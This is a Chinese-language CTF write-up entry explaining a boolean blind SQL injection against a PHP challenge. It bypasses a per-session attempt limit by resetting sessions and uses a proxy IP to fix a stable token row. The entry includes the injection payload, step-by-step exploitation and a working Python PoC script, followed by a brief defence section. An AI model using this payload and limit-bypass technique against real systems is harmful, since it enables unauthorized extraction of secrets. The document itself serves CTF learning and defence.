---
id: ctf-web-blind-sqli-session-limit-proxy-ip-token
title: 布尔盲注遇每会话 10 次限制与按 IP 重新生成的随机 token：借代理 IP 固定 token 行，跨会话重置计数盲出后以代理提交
type: scenario
domain: ctf
path: ctf/web
technique: blind-sqli-session-reset-proxy-ip-token-oracle
tags:
- ctf
- web
- sqli
- blind-sqli
- php
- session
- attempt-limit
- proxy-ip
- token
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1339
  verified_at: '2026-12-17T01:26:06+08:00'
  notes: 已对照原文与截图核对：index.php 按 REMOTE_ADDR 生成 100 字符 token 入库 users(ip,token)，play.php 拼接查询只回 True/False 且每会话 10 次，reset/新会话重置计数，用代理 IP 固定 token 行后盲注并与截图15一致；PoC 脚本与原文一致（补正了原文首行 import 缺字）；dedup 复核非同链；原文无受影响版本。
url: /docs/ctf/web/ctf-web-blind-sqli-session-limit-proxy-ip-token/
draft: false
kb_aliases:
- 次数限制盲注
- session 重置绕过次数限制
- 代理 IP 盲注 token
- 按 IP token 盲注
- reset 重置尝试次数
---

## 一句话结论

应用在会话初始化时按 `REMOTE_ADDR` 生成 100 字符随机 token 并入库 `users(ip, token)`，提交时用 `SELECT * FROM users WHERE ip='<REMOTE_ADDR>' AND token='<POST val>'` 只回 True/False，且每会话只给 10 次机会；因每次新会话都会为当前 IP 重新 INSERT 一条 token，先用代理 IP 访问一次得到唯一 token 行，再从本机用 reset+新会话重置计数、以 `val=' OR (ip='<代理IP>' AND substring(token,i,1)='c') AND '1'='1` 布尔盲注出代理 IP 的 token，最后用代理提交该 token 拿到 flag。

## 原理

- 会话初始化（index.php）：`$_SESSION['count']=0; $pass=generateRandomToken(100); INSERT INTO users (ip, token) VALUES (REMOTE_ADDR, $pass)`，然后跳转 play.php。
- play.php：`count >= 10` 就跳 reset；否则 `count++` 后执行 `SELECT * FROM users WHERE ip='<REMOTE_ADDR>' AND token='<POST val>'`，只输出 True（附带 flag.php 链接）或 Better luck next time —— 经典布尔盲注 oracle。
- 两个限制：①每会话仅 10 次；②每次新会话 index.php 都会为当前 IP 再 INSERT 一条新 token，自己 IP 的 token 行会不断增加/变化，直接盲注自己的 token 不稳定（`substring(token,…)` 会命中多行）。
- 解法：用一个代理服务器访问 index.php 一次 → 「代理 IP」在 users 表中只有唯一一条 token 行（此后不再用该代理建新会话）。攻击机自己无论怎么重置/新建会话，只影响攻击机 IP 的行，不会污染代理 IP 那行。
- 注入时显式限定 `ip='<代理IP>'`：`val=' OR (ip='<代理IP>' AND substring(token,i,1)='c') AND '1'='1`。整句为 `ip='攻击IP' AND token='' OR (ip='代理IP' AND substring(...) AND '1'='1')`，AND 优先于 OR，True 当且仅当代理 IP 那行 token 第 i 位为 c。
- 次数限制用「每次猜测前先访问 reset 清计数 + 新建 session 重新访问 index.php」绕过（计数随新会话归零）；新会话给攻击机 IP 增加的 token 行不影响按代理 IP 过滤的 oracle。

## 触发条件

- 用户输入直接拼进单引号 SQL 且有稳定 True/False 响应。
- 尝试次数限制挂在会话维度，且 reset 端点/新会话可清零。
- 被猜的「正确值」（token）按 IP 绑定且每次会话初始化重新生成入库。
- 攻击者可控制至少两个来源 IP（本机 + 代理）。

## 利用步骤

1. 审计源码确认 token 按 `REMOTE_ADDR` 入库、拼接查询与 10 次计数逻辑。
2. 用代理访问一次 index.php，建立代理 IP 的唯一 token 行，记录代理 IP。
3. 脚本循环 i=1..100、字符集字母数字：每次先 reset，再新建 session 访问 index，POST `val=' OR (ip='<代理IP>' AND substring(token,<i>,1)='<c>') AND '1'='1`；响应含 `>True<` 即猜中该位。
4. 盲出完整 token 后，用代理 IP 向 play.php 提交该 token（REMOTE_ADDR 匹配），拿到 flag.php 链接并带 token 取 flag。

## PoC

```python
import requests
url = "https://target/play.php"
injection = "' OR (ip='PROXY_IP' AND substring(token,%s,1)='%s') AND '1'='1"
token = ''
for i in range(1, 101):
  for b in 'abcdefghijklmnopqrstuvwxyz0123456789':
    requests.get(url.replace('play', 'reset'))
    s = requests.session()
    s.get(url.replace('play', 'index'))
    c = s.post(url, data={'val': injection % (i, b)}).content
    if b'>True<' in c:
      token += b
      break
```

## 变体与关联

- 相关题型：`ctf-web-order-by-row-permutation-combinatorics-single-shot-blind-guess`（单次机会盲猜的排列组合压缩）。
- 泛化：限制挂在 session 就用新会话/重置端点绕；被猜对象随会话变动就找「第二个稳定身份的记录」做盲注目标。

## 检测与防御

- SQL 参数化；尝试次数限制用服务端不可重置的持久计数（按账号/全局）并加延迟；token 一次性且绑定会话、定时失效；reset 不应恢复已用完次数；不要把不同 IP 的 token 放在同一张可注入表查询。
